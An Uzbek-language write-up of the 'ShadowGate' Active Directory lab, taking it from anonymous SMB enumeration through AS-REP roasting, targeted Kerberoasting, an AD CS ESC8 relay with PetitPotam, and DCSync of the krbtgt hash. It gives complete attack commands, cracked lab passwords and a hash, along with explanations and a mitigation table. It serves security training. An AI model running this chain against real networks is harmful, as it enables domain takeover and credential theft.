# Challenge Lab: ShadowGate

# **🏯 ShadowGate — Active Directory Write-up**

## **📌 Machine Information**

| Ma'lumot | Qiymat |
| --- | --- |
| Machine Name | ShadowGate |
| Author | 0xB1rd |
| Write-up Date | 15.06.2026 |
| Difficulty | Easy |
| Platform | Hack Smarter Labs |
| Domain | shadow.gate |
| Domain Controller | DC01 |
| Target IP | 10.0.30.253 |
| Initial Access | jtrueblood |
| Lateral Movement | bbrown |
| Privilege Escalation | AD CS ESC8 |
| Final Access | Domain Compromise |

**Asosiy maqsad:** Hech qanday credential bo‘lmagan holatdan boshlash, Active Directory'dagi noto‘g‘ri sozlamalardan foydalanib, Domain Controller darajasigacha yetib borish.

**Asosiy hujum zanjiri:**

```
Anonymous SMB Enumeration
          |
          v
AS-REP Roasting
          |
          v
jtrueblood Credentials
          |
          v
BloodHound Enumeration
          |
          v
GenericWrite over bbrown
          |
          v
Targeted Kerberoasting
          |
          v
bbrown Credentials
          |
          v
Certipy Enumeration
          |
          v
ESC8 Detection
          |
          v
PetitPotam + NTLM Relay
          |
          v
DC01$ Certificate
          |
          v
PKINIT Authentication
          |
          v
DC01$ NT Hash
          |
          v
NTDS Dump / DCSync
          |
          v
krbtgt Hash
          |
          v
Domain Compromise
```

# **1. Reconnaissance — Initial Enumeration**

Bu labda oldindan VPN orqali ichki tarmoqqa ulanish imkoniyati berilgan, lekin hech qanday username yoki password berilmagan.

Target:

```
10.0.30.253
```

Write-up'da portlar oldindan ko‘rsatilgani sababli dastlab to‘liq Nmap scan o'tkazilmagan.

## **1.1. Open Ports**

Aniqlangan portlar:

| Port | Service | Vazifasi |
| --- | --- | --- |
| 53 | DNS | Domain nomlarini IP manzilga o‘girish |
| 80 | HTTP / IIS | Web server |
| 88 | Kerberos | Domain autentifikatsiyasi |
| 135 | MSRPC | Windows Remote Procedure Call |
| 139 | NetBIOS | Eski SMB aloqa mexanizmi |
| 389 | LDAP | Active Directory ma'lumotlariga murojaat |
| 445 | SMB | Fayl va resurslarni ulashish |
| 464 | Kerberos Password | Kerberos parolini o‘zgartirish |
| 593 | RPC over HTTP | RPC aloqasi |
| 636 | LDAPS | Shifrlangan LDAP |
| 3268 | Global Catalog | Forest bo‘yicha katalog qidiruvi |
| 3269 | Global Catalog SSL | Shifrlangan Global Catalog |
| 3389 | RDP | Masofaviy Windows desktop |
| 5985 | WinRM | Windows Remote Management |
| 9389 | AD Web Services | Active Directory boshqaruv xizmati |

LDAP banner orqali domain nomi aniqlandi:

```
shadow.gate
```

`/etc/hosts` fayliga quyidagilar qo‘shildi:

```
10.0.30.253 shadow.gate
10.0.30.253 DC01.shadow.gate
```

**Nima uchun kerak?**

Active Directory'da ko‘p xizmatlar faqat IP bilan emas, balki domain va hostname orqali ham ishlaydi. Shu sababli DNS nomlarini to‘g‘ri resolve qilish muhim.

# **2. SMB Enumeration — Username'larni aniqlash**

**SMB (Server Message Block)** — Windows tizimlarida fayllar va resurslarni tarmoq orqali ulashish protokoli.

**Anonymous SMB** — username va password bermasdan SMB'ga ulanish imkoniyati.

Tekshirish:

```
nxc smb 10.0.30.253 -u '' -p '' --users
```

Parametrlar:

- `nxc` — NetExec vositasi.
- `smb` — SMB protokoli orqali ishlash.
- `-u ''` — bo‘sh username.
- `-p ''` — bo‘sh password.
- `--users` — domain user'larni ro‘yxatlash.

Natijada 12 ta foydalanuvchi aniqlandi:

```
Administrator
Guest
krbtgt
ATHENA
mbrownlee
bbrown
jtrueblood
jsmith
clocke
tclarke
jbradford
amoss
```

Hostname:

```
DC01
```

Username'lar `usernames.txt` fayliga saqlandi.

**Muhim kuzatuv:**

Anonymous SMB orqali foydalanuvchilar ro‘yxatini olish mumkin ekan.

**Keyingi qadam:** Topilgan username'larni Kerberos AS-REP Roasting uchun tekshirish.

# **3. Initial Access — AS-REP Roasting**

## **3.1. AS-REP Roasting nima?**

**AS-REP Roasting** — Active Directory'da Kerberos pre-authentication o‘chirilgan foydalanuvchilarning parolini offline crack qilish usuli.

### **Kerberos pre-authentication nima?**

Normal Kerberos autentifikatsiyasida foydalanuvchi KDC'ga (Key Distribution Center) murojaat qilishdan oldin o‘zini tasdiqlashi kerak.

Agar pre-authentication o‘chirilgan bo‘lsa, KDC foydalanuvchidan oldindan autentifikatsiya talab qilmasdan AS-REP javobini qaytarishi mumkin.

Ushbu javobning bir qismi foydalanuvchi parolidan hosil qilingan kalit bilan shifrlangan bo‘ladi.

Hujumchi shu ma'lumotni olib, o‘z kompyuterida parolni taxmin qilib tekshiradi. Bu **offline cracking** deyiladi.

## **3.2. AS-REP Hash olish**

```
nxc ldap 10.0.30.253 -u usernames.txt -p '' --asreproast output.txt
```

Parametrlar:

- `ldap` — Active Directory LDAP xizmati.
- `-u usernames.txt` — tekshiriladigan username'lar.
- `-p ''` — bo‘sh password.
- `--asreproast` — AS-REP Roasting orqali hash olish.
- `output.txt` — topilgan hashni saqlash.

Natijada `jtrueblood` uchun hash olindi.

Hash formati:

```
$krb5asrep$23$jtrueblood@SHADOW.GATE:...
```

`$krb5asrep$` — bu AS-REP Roasting hash formati.

## **3.3. Hashni crack qilish**

```
hashcat jtrueblood_hash.txt /usr/share/wordlists/rockyou.txt
```

Natija:

```
jtrueblood : blood_brothers
```

Hashcat ma'lumotlari:

```
Hash.Mode: 18200
Kerberos 5, etype 23, AS-REP
Status: Cracked
```

**18200** — Hashcat'dagi Kerberos 5 AS-REP hash turi uchun mode.

## **3.4. Credential'ni tekshirish**

```
nxc smb 10.0.30.253 -u 'jtrueblood' -p 'blood_brothers' --shares
```

Natijada login muvaffaqiyatli bo‘ldi.

SMB share'lar orasida `CertEnroll` ham ko‘rindi.

**CertEnroll nima?**

AD CS bilan bog‘liq sertifikat fayllari joylashadigan tarmoq share'i.

Bu tizimda Active Directory Certificate Services mavjudligiga dastlabki ishora bo‘ldi.

**Natija:**

```
Username: jtrueblood
Password: blood_brothers
```

**Xulosa:** Birinchi haqiqiy domain user credential qo‘lga kiritildi.

# **4. BloodHound Enumeration — AD Huquqlarini Aniqlash**

**BloodHound** — Active Directory'dagi foydalanuvchilar, guruhlar, kompyuterlar va ular orasidagi huquqlarni grafik ko‘rinishda tahlil qiluvchi vosita.

Bu bosqichda maqsad — `jtrueblood` hisobida qanday huquqlar borligini aniqlash.

### **4.1. BloodHound ma'lumotlarini yig‘ish**

```
nxc ldap 10.0.30.253 -u 'jtrueblood' -p 'blood_brothers' --bloodhound --collection All --dns-server 10.0.30.253
```

Parametrlar:

- `ldap` — Active Directory bilan LDAP orqali aloqa.
- `--bloodhound` — BloodHound uchun ma'lumot yig‘ish.
- `--collection All` — mavjud barcha asosiy ma'lumotlarni yig‘ish.
- `--dns-server` — domain nomlarini resolve qilish uchun DNS server.

Olingan ma'lumotlar BloodHound'ga import qilinib, tahlil qilindi.

### **4.2. GenericWrite huquqi aniqlandi**

BloodHound quyidagi aloqani ko‘rsatdi:

```
jtrueblood
    |
    | GenericWrite
    v
bbrown
```

**GenericWrite nima?**

Active Directory'dagi obyektning ayrim atributlarini o‘zgartirish imkonini beradigan ruxsat.

Masalan, ushbu holatda `jtrueblood` hisobidan `bbrown` obyektiga SPN atributini qo‘shish mumkin edi.

Muhim: GenericWrite foydalanuvchi parolini to‘g‘ridan-to‘g‘ri almashtirish huquqini bermaydi.

### **4.3. ADCS-READERS guruhi**

BloodHound'da yana bir muhim ma'lumot aniqlandi:

```
bbrown
   |
   v
ADCS-READERS
```

`bbrown` — `ADCS-READERS` guruhining a'zosi.

Bu guruh a'zoligi keyingi bosqichda AD CS konfiguratsiyasini tekshirish uchun muhim bo‘ldi.

**Natija:**

- `jtrueblood` hisobida `bbrown` ustidan GenericWrite bor.
- `bbrown` ADCS-READERS guruhiga a'zo.

**Keyingi qadam:** GenericWrite orqali Targeted Kerberoasting bajarish.

# **5. Lateral Movement — Targeted Kerberoasting**

## **5.1. Targeted Kerberoasting nima?**

**Kerberoasting** — Kerberos xizmat ticketi (TGS) ning shifrlangan qismini olib, foydalanuvchi parolini offline crack qilish usuli.

Buning uchun odatda hisobda SPN (Service Principal Name) bo‘lishi kerak.

**Targeted Kerberoasting** — o‘zgartirish huquqi mavjud bo‘lgan hisobga vaqtincha SPN qo‘shib, undan TGS hash olish usuli.

Bu labda:

- `jtrueblood` — SPN qo‘shish uchun ishlatilgan hisob.
- `bbrown` — SPN qo‘shiladigan hisob.
- `GenericWrite` — bu amalni bajarishga imkon bergan huquq.

## **5.2. Targeted Kerberoast bajarish**

```
./targetedKerberoast.py -v -d 'shadow.gate' -u 'jtrueblood' -p 'blood_brothers'
```

Jarayon:

1. LDAP orqali Active Directory'ga ulanadi.
2. `bbrown` obyektiga SPN qo‘shadi.
3. `bbrown` uchun Kerberos TGS ticket so‘raydi.
4. TGS javobidan hash oladi.
5. Qo‘shilgan SPN'ni qayta olib tashlaydi.

Natijada quyidagi formatdagi hash olindi:

```
$krb5tgs$23$*bbrown$SHADOW.GATE$...
```

`$krb5tgs$` — Kerberos TGS hash formati.

## **5.3. Hashni crack qilish**

```
hashcat bbrown_hash.txt /usr/share/wordlists/rockyou.txt
```

Hashcat ma'lumotlari:

```
Hash.Mode: 13100
Kerberos 5, etype 23, TGS-REP
Status: Cracked
```

**13100** — Kerberos TGS-REP hash uchun Hashcat mode.

Natija:

```
bbrown : 12345678
```

## **5.4. Credential'ni tekshirish**

```
nxc smb 10.0.30.253 -u 'bbrown' -p '12345678' --shares
```

Login muvaffaqiyatli bo‘ldi.

**Natija:**

```
Username: bbrown
Password: 12345678
Group: ADCS-READERS
```

**Xulosa:** GenericWrite huquqi orqali Targeted Kerberoasting bajarildi va ikkinchi foydalanuvchining paroli olindi.

# **6. Certipy Enumeration — AD CS Tekshiruvi**

## **6.1. AD CS nima?**

**AD CS (Active Directory Certificate Services)** — Windows domain ichida raqamli sertifikatlarni chiqarish va boshqarish xizmati.

Sertifikatlar foydalanuvchilar va kompyuterlarning shaxsini tasdiqlash uchun ishlatiladi.

AD CS quyidagi tushunchalardan tashkil topadi:

| Tushuncha | Vazifasi |
| --- | --- |
| CA | Sertifikat chiqaruvchi Certificate Authority |
| Certificate Template | Sertifikat qanday shartlar bilan berilishini belgilaydi |
| Web Enrollment | HTTP/HTTPS orqali sertifikat so‘rash xizmati |
| Certificate | Raqamli identifikatsiya |
| Private Key | Sertifikatga tegishli maxfiy kalit |

## **6.2. Certipy nima?**

**Certipy** — Active Directory Certificate Services'ni enumeratsiya qilish, konfiguratsiyani tekshirish va AD CS bilan bog‘liq zaifliklarni aniqlash vositasi.

Bu labda `bbrown` hisobidan foydalanildi.

```
certipy-ad find -u 'bbrown' -p '12345678' -dc-ip '10.0.30.253' -stdout -vulnerable
```

Parametrlar:

- `find` — AD CS konfiguratsiyasini qidirish.
- `-u` — username.
- `-p` — password.
- `-dc-ip` — Domain Controller IP manzili.
- `-stdout` — natijani terminalga chiqarish.
- `-vulnerable` — aniqlangan zaif konfiguratsiyalarni ko‘rsatish.

## **6.3. Aniqlangan Certificate Authority**

Natijada quyidagi ma'lumotlar topildi:

| Ma'lumot | Qiymat |
| --- | --- |
| CA Name | shadow-DC01-CA |
| DNS Name | DC01.shadow.gate |
| Web Enrollment HTTP | Enabled |
| Web Enrollment HTTPS | Disabled |
| Enroll Permission | Authenticated Users |

Certipy quyidagi xabarni ko‘rsatdi:

```
[!] Vulnerabilities
ESC8: Web Enrollment is enabled over HTTP.
```

Bu ESC8 zaifligiga ishora qildi.

**Nima uchun muhim?**

Web Enrollment HTTP orqali ishlayotgan bo‘lsa va NTLM autentifikatsiyasi relay himoyalarisiz qabul qilinsa, hujumchi autentifikatsiyani boshqa xizmatga uzatishi mumkin.

## **6.4. Certificate Template'larni tekshirish**

Birinchi buyruqda `-vulnerable` ishlatilgani sababli template'lar to‘liq ko‘rsatilmagan.

Shuning uchun Certipy yana ishga tushirildi:

```
certipy-ad find -u 'bbrown' -p '12345678' -dc-ip '10.0.30.253' -stdout
```

Natijada `DomainController` template aniqlandi.

Muhim xususiyatlari:

| Xususiyat | Qiymat |
| --- | --- |
| Template Name | DomainController |
| Enabled | True |
| Client Authentication | True |
| Server Authentication | True |
| Manager Approval | False |
| Authorized Signatures Required | 0 |
| Enrollment Rights | Domain Controllers va tegishli admin guruhlari |

**DomainController template nima?**

Bu Domain Controller kompyuter hisoblari uchun sertifikat chiqarishda ishlatiladigan template.

Ushbu template orqali chiqarilgan sertifikat Client Authentication uchun ishlatilishi mumkin.

**Muhim farq:** `bbrown` ushbu template'dan bevosita foydalanish huquqiga ega emas. Keyingi bosqichda relay orqali Domain Controller'ning o‘z autentifikatsiyasi ishlatiladi.

**Xulosa:** HTTP Web Enrollment konfiguratsiyasidagi ESC8 zaifligi aniqlandi.

# **7. Privilege Escalation — ESC8 + PetitPotam + NTLM Relay**

## **7.1. ESC8 nima?**

**ESC8** — AD CS Web Enrollment xizmatida HTTP va NTLM autentifikatsiyasi noto‘g‘ri himoyalangani sababli NTLM Relay hujumiga imkon beradigan zaif konfiguratsiya.

Oddiy qilib:

1. Domain Controller o‘zini autentifikatsiya qiladi.
2. Hujumchi shu autentifikatsiya jarayonini ushlab oladi.
3. Uni AD CS Web Enrollment xizmatiga uzatadi.
4. CA Domain Controller nomidan sertifikat chiqaradi.

Bu yerda muammo sertifikatning o‘zida emas, balki autentifikatsiyani qabul qilish usulida.

## **7.2. PetitPotam nima?**

**PetitPotam** — Windows'ning MS-EFSRPC mexanizmidan foydalanib, masofadagi kompyuterni hujumchi belgilagan manzilga autentifikatsiya qilishga undaydigan usul.

Bu labda PetitPotam yordamida `DC01` ning autentifikatsiya qilishi trigger qilindi.

## **7.3. NTLM Relay nima?**

**NTLM Relay** — bir tizimdan kelgan NTLM autentifikatsiya jarayonini boshqa xizmatga uzatish usuli.

Bu labda:

- Manba: DC01 SMB autentifikatsiyasi.
- Qabul qiluvchi: AD CS HTTP Web Enrollment.
- Natija: DC01$ nomidan sertifikat chiqarilishi.

## **7.4. Certipy Relay**

Relay server ishga tushirildi:

```
certipy-ad relay -target 'http://10.0.30.253' -template 'DomainController' -subject 'CN=DC01$'
```

Parametrlar:

- `relay` — NTLM Relay xizmatini ishga tushirish.
- `-target` — AD CS Web Enrollment manzili.
- `-template` — ishlatiladigan certificate template.
- `-subject` — sertifikat subject nomi.

Certipy quyidagi endpoint'ga murojaat qiladi:

```
/certsrv/certfnsh.asp
```

Relay server 445-portda tinglay boshlaydi.

## **7.5. PetitPotam Trigger**

Boshqa terminalda NetExec orqali PetitPotam ishga tushirildi:

```
nxc smb 10.0.30.253 -u 'bbrown' -p '12345678' -M coerce_plus -o LISTENER=10.200.58.13 METHOD=PetitPotam
```

Parametrlar:

- `-M coerce_plus` — autentifikatsiyani trigger qilish moduli.
- `LISTENER` — hujumchi mashinasining IP manzili.
- `METHOD=PetitPotam` — ishlatiladigan coercion usuli.

`10.200.58.13` — write-up'dagi hujumchi IP manzili. Boshqa labda bu IP o‘zgarishi mumkin.

Natija:

```
VULNERABLE, PetitPotam
Exploit Success, efsrpc\EfsRpcAddUsersToFile
```

## **7.6. Sertifikat olish**

DC01 autentifikatsiyasi relay serverga kelib tushdi.

Certipy natijasi:

```
Authenticating connection ... SUCCEED
Requesting certificate for '\\'
based on the template 'DomainController'

Certificate issued
Got certificate with subject: CN=DC01.shadow.gate

Saving certificate and private key to 'dc01.pfx'
```

Natijada:

```
dc01.pfx
```

fayli yaratildi.

**PFX nima?**

PFX — sertifikat va unga tegishli private key'ni saqlaydigan fayl formati.

- Certificate — identifikatsiyani tasdiqlaydi.
- Private Key — shu identifikatsiyani isbotlashda ishlatiladi.

**Xulosa:** `DC01$` kompyuter hisobi nomidan foydalanish uchun sertifikat olindi.

# **8. PKINIT — DC01$ sifatida autentifikatsiya**

## **8.1. PKINIT nima?**

**PKINIT (Public Key Cryptography for Initial Authentication)** — Kerberos'da oddiy password o‘rniga sertifikat va private key orqali autentifikatsiya qilish mexanizmi.

Bu bosqichda oldingi bosqichda olingan `dc01.pfx` fayli ishlatiladi.

## **8.2. Certipy Auth**

```
certipy-ad auth -pfx dc01.pfx -dc-ip 10.0.30.253
```

Parametrlar:

- `auth` — autentifikatsiya qilish.
- `-pfx` — sertifikat va private key fayli.
- `-dc-ip` — Domain Controller IP.

Natija:

```
Using principal: 'dc01$@shadow.gate'
Trying to get TGT...
Got TGT
Saving credential cache to 'dc01.ccache'
Trying to retrieve NT hash for 'dc01$'
Got hash for 'dc01$@shadow.gate'
```

## **8.3. Natijani tushunish**

Bu yerda ikkita muhim natija olindi:

**1. TGT**

TGT — Kerberos Ticket Granting Ticket.

Bu ticket orqali foydalanuvchi boshqa xizmatlar uchun Kerberos ticketlarini so‘rashi mumkin.

**2. DC01$ NT Hash**

`DC01$` — Domain Controller'ning computer account'i.

Active Directory'da kompyuter hisoblari nomining oxirida `$` belgisi bo‘ladi.

Natijada `DC01$` hisobining NT hash qiymati olindi.

**Muhim:** `DC01$` hash va `krbtgt` hash bir xil emas.

- `DC01$` — Domain Controller computer account.
- `krbtgt` — Kerberos xizmat hisobi.

**Xulosa:** Endi `DC01$` hisobining autentifikatsiya ma'lumotlari mavjud.

# **9. NTDS Dump — krbtgt Hashini olish**

## **9.1. NTDS.dit nima?**

`NTDS.dit` — Active Directory'ning asosiy ma'lumotlar bazasi.

Unda domain foydalanuvchilari, guruhlar va boshqa obyektlarga tegishli ma'lumotlar saqlanadi.

## **9.2. DCSync nima?**

**DCSync** — Active Directory replikatsiya mexanizmidan foydalanib, boshqa hisoblarning credential ma'lumotlarini so‘rash usuli.

Domain Controller'lar o‘zaro ma'lumotlarni replikatsiya qiladi.

Agar hisobda kerakli replikatsiya huquqlari bo‘lsa, u boshqa hisoblarning hashlarini so‘rashi mumkin.

Muhim huquqlar:

- `DS-Replication-Get-Changes`
- `DS-Replication-Get-Changes-All`

Domain Controller computer account'lari odatda replikatsiya uchun kerakli huquqlarga ega.

## **9.3. NTDS Dump**

Write-up'da quyidagi buyruq ishlatilgan:

```
nxc smb 10.0.30.253 -u 'DC01$' -H '<DC01_NT_HASH>' --ntds --user KRBTGT
```

Parametrlar:

- `-u 'DC01$'` — Domain Controller computer account.
- `-H` — NT hash orqali autentifikatsiya.
- `--ntds` — NTDS ma'lumotlarini olish.
- `--user KRBTGT` — natijada KRBTGT hisobini tanlash.

Natijada quyidagi xabar chiqdi:

```
RemoteOperations failed:
DCERPC Runtime Error: code: 0x5 - rpc_s_access_denied

Dumping the NTDS...

krbtgt:502:aad3b435b51404eeaad3b435b51404ee:b5509cbfe52e94940c0ec99b21e09802:::
```

### **Nima uchun Access Denied chiqdi?**

NetExec dastlab Remote Registry orqali kerakli ma'lumotni olishga harakat qiladi.

Bu usulda `DC01$` administrator huquqiga ega bo‘lmagani sababli `Access Denied` chiqdi.

Lekin keyingi DCSync/replikatsiya usuli ishladi.

**Muhim:** NTDS dump jarayonida NetExec bu holatda `NTDS.dit` faylini to‘g‘ridan-to‘g‘ri o‘qimaydi. U Domain Controller'dan replikatsiya mexanizmi orqali so‘rov yuboradi.

Natijada `krbtgt` hash olindi.

```
krbtgt NT Hash:
b5509cbfe52e94940c0ec99b21e09802
```

**Xulosa:** Domain'ning eng muhim Kerberos maxfiy kalitlaridan biri qo‘lga kiritildi.

# **10. Final Result — Domain Compromise**

## **10.1. KRBTGT nima?**

`krbtgt` — Active Directory'dagi Kerberos xizmat hisobidir.

U Kerberos TGT ticketlarini imzolash va tekshirish uchun ishlatiladigan maxfiy kalit bilan bog‘liq.

## **10.2. Golden Ticket nima?**

**Golden Ticket** — `krbtgt` maxfiy kaliti yordamida soxta Kerberos TGT yaratish hujumi.

Bu orqali domain ichida yuqori huquqli hisob nomidan autentifikatsiya qilish imkoniyati paydo bo‘lishi mumkin.

Shuning uchun `krbtgt` hashining qo‘lga kiritilishi butun domain komprometatsiyasi hisoblanadi.

**Final natija:**

```
Domain: shadow.gate
Domain Controller: DC01
KRBTGT Hash: Obtained
Status: Domain Compromised
```

# **11. Attack Chain — Umumiy Workflow**

```
             INITIAL RECON
                  |
                  v
          Anonymous SMB
                  |
                  v
          User Enumeration
                  |
                  v
           AS-REP Roasting
                  |
                  v
       jtrueblood : blood_brothers
                  |
                  v
          BloodHound Scan
                  |
                  v
       GenericWrite -> bbrown
                  |
                  v
       Targeted Kerberoasting
                  |
                  v
          bbrown : 12345678
                  |
                  v
        Certipy Enumeration
                  |
                  v
             ESC8 Found
                  |
                  v
       PetitPotam + NTLM Relay
                  |
                  v
          DC01$ Certificate
                  |
                  v
               PKINIT
                  |
                  v
           DC01$ NT Hash
                  |
                  v
          NTDS Dump / DCSync
                  |
                  v
            KRBTGT Hash
                  |
                  v
          DOMAIN COMPROMISE
```

# **12. Key Takeaways — O‘rganilgan Tushunchalar**

| Tushuncha | Vazifasi |
| --- | --- |
| SMB | Windows resurslarini tarmoq orqali ulashish |
| Anonymous SMB | Credentialsiz SMB ulanish |
| LDAP | Active Directory ma'lumotlariga murojaat |
| Kerberos | Domain autentifikatsiya protokoli |
| AS-REP Roasting | Pre-authentication o‘chirilgan hisobni crack qilish |
| Hashcat | Hashlarni offline crack qilish |
| BloodHound | AD huquqlarini grafik tahlil qilish |
| GenericWrite | AD obyekt atributlarini o‘zgartirish huquqi |
| SPN | Xizmatni Active Directory'da identifikatsiya qilish |
| Kerberoasting | TGS hashini olib crack qilish |
| AD CS | Sertifikatlarni boshqarish xizmati |
| Certipy | AD CS enumeration va audit |
| ESC8 | Web Enrollment orqali NTLM Relay xavfi |
| PetitPotam | Kompyuterni autentifikatsiya qilishga undash |
| NTLM Relay | Autentifikatsiya jarayonini boshqa xizmatga uzatish |
| PFX | Sertifikat va private key saqlanadigan fayl |
| PKINIT | Sertifikat orqali Kerberos autentifikatsiyasi |
| TGT | Kerberos Ticket Granting Ticket |
| DCSync | AD replikatsiyasi orqali credential olish |
| NTDS.dit | Active Directory ma'lumotlar bazasi |
| KRBTGT | Kerberos TGT imzolash kaliti bilan bog‘liq hisob |
| Golden Ticket | Soxta Kerberos TGT yaratish |

# **13. Defensive Perspective — Himoyalanish Choralari**

| Zaiflik | Himoyalanish |
| --- | --- |
| Anonymous SMB | Anonymous va Guest access'ni o‘chirish |
| AS-REP Roasting | Kerberos pre-authentication'ni yoqish |
| GenericWrite | AD obyektlaridagi ortiqcha ruxsatlarni olib tashlash |
| Weak Password | Kuchli va noyob parollardan foydalanish |
| ESC8 | HTTP Web Enrollment'ni o‘chirish, HTTPS va channel binding himoyalarini yoqish |
| NTLM Relay | NTLM'dan foydalanishni cheklash va relay himoyalarini yoqish |
| DCSync | Replikatsiya huquqlarini faqat zarur hisoblarda qoldirish |
| KRBTGT Compromise | KRBTGT kalitlarini xavfsiz boshqarish va komprometatsiyada to‘g‘ri reset qilish |

**Muhim eslatma:** SMB Signing bu labdagi ESC8 relay muammosining asosiy himoyasi emas. Chunki relay'ning qabul qiluvchi tomoni SMB emas, HTTP Web Enrollment edi.

# **14. Questions for Self-Study**

Quyidagi savollarni o‘zing mustaqil tushuntirib ko‘r.

- [ ]  Anonymous SMB nima va nima sababdan xavfli?
- [ ]  Kerberos pre-authentication nima vazifani bajaradi?
- [ ]  AS-REP Roasting va Kerberoasting o‘rtasidagi farq nima?
- [ ]  `$krb5asrep$` va `$krb5tgs$` hash formatlari nimani anglatadi?
- [ ]  GenericWrite qanday imkoniyat beradi?
- [ ]  Nima uchun GenericWrite password reset qilishga yetarli emas?
- [ ]  SPN nima va Targeted Kerberoasting'da nima uchun kerak?
- [ ]  BloodHound qanday qilib hujum yo‘lini aniqlaydi?
- [ ]  AD CS nima vazifani bajaradi?
- [ ]  Certificate Template va CA o‘rtasidagi farq nima?
- [ ]  ESC8 zaifligining asosiy sababi nima?
- [ ]  PetitPotam va NTLM Relay qanday farq qiladi?
- [ ]  Nima uchun DC01$ sertifikatini olish mumkin bo‘ldi?
- [ ]  PFX faylida nimalar saqlanadi?
- [ ]  PKINIT nima?
- [ ]  DC01$ va krbtgt hisoblari o‘rtasida qanday farq bor?
- [ ]  DCSync qanday ishlaydi?
- [ ]  Nima uchun DC01$ replikatsiya huquqlariga ega?
- [ ]  KRBTGT hash nima uchun juda muhim?
- [ ]  Golden Ticket nima?

# **15. Final Status**

| Natija | Status |
| --- | --- |
| Anonymous SMB Enumeration |  |
| jtrueblood Credentials |  |
| BloodHound Enumeration |  |
| bbrown Credentials |  |
| ESC8 Identified |  |
| DC01$ Certificate |  |
| DC01$ NT Hash |  |
| KRBTGT Hash |  |
| Domain Compromise |  |

**Machine:** ShadowGate

**Domain:** shadow.gate

**Final Objective:** Domain Compromise ✓

**Write-up manbasi:** [ShadowGate — WireHawk Security](https://blog.wirehawksecurity.com/posts/shadowgate/?utm_source=chatgpt.com).

Hack Smarter Labs+1